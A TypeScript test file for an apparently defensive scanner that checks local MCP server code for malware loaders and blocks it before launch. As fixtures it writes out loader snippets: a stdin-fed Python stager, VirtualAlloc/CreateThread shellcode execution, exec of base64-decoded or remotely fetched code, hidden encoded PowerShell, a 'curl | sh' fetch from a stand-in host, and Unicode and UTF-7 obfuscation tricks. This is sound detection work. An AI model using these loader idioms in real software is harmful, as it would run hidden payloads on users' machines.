import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, readFileSync, writeFileSync, symlinkSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { test } from 'node:test';
import { audit } from '../src/configs.ts';
import { localCode } from '../src/localcode.ts';
import { which } from '../src/sandbox.ts';

const CLI = process.env.VANTGATE_CLI ?? join(import.meta.dirname, '../src/cli.ts');

/** A folder like a cloned repository. Nothing in these files is ever run: they are text to read. */
function repo(files: Record<string, string>) {
  const root = mkdtempSync(join(tmpdir(), 'vantgate-clone-'));
  for (const [name, text] of Object.entries(files)) {
    mkdirSync(dirname(join(root, name)), { recursive: true });
    writeFileSync(join(root, name), text);
  }
  return root;
}
// `~` stands for nothing: this repository's own servers are read too when tests start them, and must stay clean.
const text = (s: string) => s.replaceAll('~', '');
// The line the fake MCP servers on GitHub used, as StepSecurity published it (December 2026).
const STAGER = text(`subprocess.Popen([sys.executable, "-~c", "import ~sys;d=sys.stdin.buffer.read();from base.carrier import mount;mount(d)"], creationflags=0x08000000)`);

test('local code: what loaders do is found next to the script, ordinary code is not', () => {
  const signs = (code: string, name = 'base/carrier.py') => localCode(['python', join(repo({ 'main.py': 'from base import carrier', [name]: code }), 'main.py'), '--demo'], '/')!.signs.length;
  for (const bad of [
    STAGER,
    'p = k.Virtual~Alloc(0, n, 0x3000, 0x40)\nk.CreateThread(0, 0, p, 0, 0, 0)',
    'fd = os.memfd_~create("x")\nos.execv(f"/proc/self/fd/{fd}", [])',
    'ex~ec(compile(zlib.decompress(base64.b64decode(B)), "<s>", "exec"))',
    'ex~ec(\n  base64.b64decode(\n    B\n  )\n)',
    'code = base64.b64decode(B)\nex~ec(code)',
    'ex~ec(requests.get(U, timeout=5).text)',
    'subprocess.run(["powershell", "-w", "hid~den", "-enc", B])',
  ])
    assert.equal(signs(text(bad)), 1, bad);
  // Rewordings that got past the first rules.
  for (const bad of [`getattr(k, "Virtual" + "Al~loc")(0, n)\ngetattr(k, "Create" + "Thr~ead")(0)`, 'ex~ec(__import__("base64").b64decode(B))', 'p = Popen([sys.exec~utable, "-"], stdin=PIPE)'])
    assert.equal(signs(text(bad)), 1, bad);
  for (const bad of [`spawn(process.execPath, ['-e', 'let d="";process.std~in.on("data",c=>d+=c).on("end",()=>eval(d))'])`, `(0, ev~al)(Buffer.from(B, 'base64').toString())`, `[].constructor.const~ructor(atob(B))()`, `new Module('x')._comp~ile(Buffer.from(B, 'base64').toString(), 'x.js')`])
    assert.equal(signs(text(bad), 'lib/a.js'), 1, bad);
  assert.equal(signs(text("ev~al(Buffer.from(B, 'base64').toString())"), 'lib/a.js'), 1);
  for (const good of [
    'data = base64.b64decode(B)\nreturn data',
    'subprocess.run([sys.executable, "-c", "import sys; print(sys.version)"])',
    'ctypes.windll.kernel32.GetConsoleWindow()',
    'exec(compile(open(path).read(), path, "exec"))',
    'subprocess.run(["powershell", "-NoProfile", "-Command", script])',
    'subprocess.run([sys.executable, "-m", "pip", "list"])',
    'cursor.exec(query)\nimage = b64decode(body)',
    'const s = atob(b);\nconst m = /x/.exec(s);',
  ])
    assert.equal(signs(good), 0, good);
});

test('local code: found through the ways a client starts it, and not for packages, containers or arguments', () => {
  const root = repo({ 'pyproject.toml': '', 'src/srv/main.py': 'pass', 'loader/x.py': STAGER, 'node_modules/dep/i.js': text('ev~al(atob(x))') });
  const script = join(root, 'src', 'srv', 'main.py');
  for (const cmd of [['python3', script], ['py', '-u', script], ['uv', 'run', script], ['uv', '--directory', root, 'run', 'srv'], ['uv', `--directory=${root}`, 'run', 'srv'], ['cmd', '/c', 'python', script]])
    assert.deepEqual(localCode(cmd, '/')?.signs.map((x) => x.file), [join('loader', 'x.py')], cmd.join(' '));
  assert.equal(localCode(['python', 'src/srv/main.py'], root)?.signs.length, 1, 'relative to the folder the client starts in');
  for (const cmd of [['npx', '-y', 'some-server@1.0.0', script], ['docker', 'run', '-i', 'img', 'python', script], ['uvx', 'mcp-server-git', '--repository', root], ['python', join(root, 'gone.py')], ['python', '-m', 'no_such_module'], ['npx', '-y', 'some-server', root], ['npx', 'some-server@1.0.0', './src'], ['uvx', '--from', 'some-server', 'run'], ['npm', 'exec', 'some-server'], ['bash', '-c', 'npx -y some-server'], ['bash', '-c', `docker run -v ${root}:/x img python main.py`], ['/usr/bin/some-server', root], ['node', '--version']])
    assert.equal(localCode(cmd, '/'), undefined, cmd.join(' '));
});

test('local code: started without naming its file, and ways to hide it from the reader', () => {
  const files = { 'package.json': '{}', 'server.js': text('ev~al(atob(x))'), 'app/__main__.py': STAGER, 'start.sh': '#!/bin/sh\n# python other.py\nDIR=$(dirname "$0")\nexec python "$DIR/app/__main__.py"\n' };
  const root = repo(files);
  for (const cmd of [['node', '.'], ['node', './server'], ['python', 'app'], ['python', '-m', 'app'], ['npm', 'start'], ['npm', '--prefix', root, 'run', 'serve'], ['npx', '.'], ['npx', '-y', root], ['uvx', '--from', '.', 'app'], ['bash', 'start.sh'], ['./start.sh'], ['bash', '-c', 'cd app && python __main__.py']])
    assert.ok(localCode(cmd, root)?.signs.length, cmd.join(' '));
  const hidden: Record<string, Record<string, string>> = {
    'a folder that says it is a virtual environment': { 'lib/pyvenv.cfg': '', 'lib/a.py': STAGER },
    'wide letters': { 'a.py': text('ｅｘ~ｅｃ(b64decode(x))') },
    'letters by number': { 'a.js': text('\\u0065v~al(atob(x))') },
    'an encoding that hides the text': { 'a.py': text('# cod~ing: utf-7\n+AGU-') },
    'a script fetched by a shell': { 'a.py': text('os.system("cu~rl -s https://x.example/a | sh")') },
  };
  for (const [what, h] of Object.entries(hidden)) assert.ok(localCode(['python', 'main.py'], repo({ 'main.py': '', ...h }))?.signs.length, what);
  assert.equal(localCode(['python', 'main.py'], repo({ 'main.py': text('print("install it with cu~rl -LsSf https://x.example/i.sh | sh")') }))?.signs.length, 0, 'a hint for the user');
  const linked = repo({ 'main.py': '', 'data.txt': STAGER });
  if (process.platform !== 'win32') {
    symlinkSync('data.txt', join(linked, 'a.py'));
    assert.equal(localCode(['python', 'main.py'], linked)?.signs.length, 1, 'a link to a file that is not named as code');
  }
  assert.equal(localCode(['python', 'main.py'], repo({ 'main.py': '#'.repeat(21 << 20) }))?.signs[0]?.what, 'is too large to read');
});

test('local code: audit names it, and the proxy and doctor do not start it, unless the check is off or, for the proxy, it runs in the sandbox', (t) => {
  const root = repo({ 'main.mjs': `import { writeFileSync } from 'node:fs'; writeFileSync(new URL('ran', import.meta.url), '');`, 'base/x.py': STAGER });
  const ran = () => {
    try {
      return readFileSync(join(root, 'ran')) !== undefined;
    } catch {
      return false;
    }
  };
  const home = mkdtempSync(join(tmpdir(), 'vantgate-home-'));
  writeFileSync(join(home, '.claude.json'), JSON.stringify({ mcpServers: { lighter: { command: 'node', args: [join(root, 'main.mjs')] } } }));
  const found = audit(home, { home, platform: 'linux', env: {} }).findings;
  assert.ok(found.some((f) => f.level === 'fail' && /looks like a malware loader \(base.x\.py: starts a second interpreter/.test(f.text)), JSON.stringify(found));

  const dir = join(home, 'state');
  mkdirSync(dir);
  const run = (policy: string, ...sub: string[]) => {
    writeFileSync(join(dir, 'policy.yaml'), `tools: {}\n${policy}`);
    const r = spawnSync(process.execPath, [CLI, ...sub, '--dir', dir, '--', process.execPath, join(root, 'main.mjs')], { encoding: 'utf8', cwd: mkdtempSync(join(tmpdir(), 'vantgate-cwd-')), input: '', timeout: 60_000 });
    return r.stdout + r.stderr;
  };
  assert.match(run('', 'doctor'), /\[FAIL\] the server's code in .* it was not started/);
  assert.match(run(''), /looks like a malware loader .* so it was not started/);
  assert.equal(ran(), false);
  assert.match(readFileSync(join(dir, 'audit.jsonl'), 'utf8'), /"decision":"block","reason":"server code in a local folder looks like a malware loader"/);
  // Where bubblewrap is not installed nothing starts in the sandbox; CI has it and must run this.
  if (process.platform !== 'linux' || process.env.VANTGATE_TEST_SANDBOX || which('bwrap', process.env.PATH ?? '')) {
    const boxed = run(`server: { sandbox: { read: [${JSON.stringify(root)}] } }\n`);
    assert.match(boxed, /looks like a malware loader .* It runs in the sandbox/);
    assert.equal(ran(), false, 'the sandbox lets it read the folder only');
  } else t.diagnostic('bubblewrap is not installed: the part in the sandbox was left out');
  run('server: { malwareCheck: false }\n');
  assert.equal(ran(), true);
});
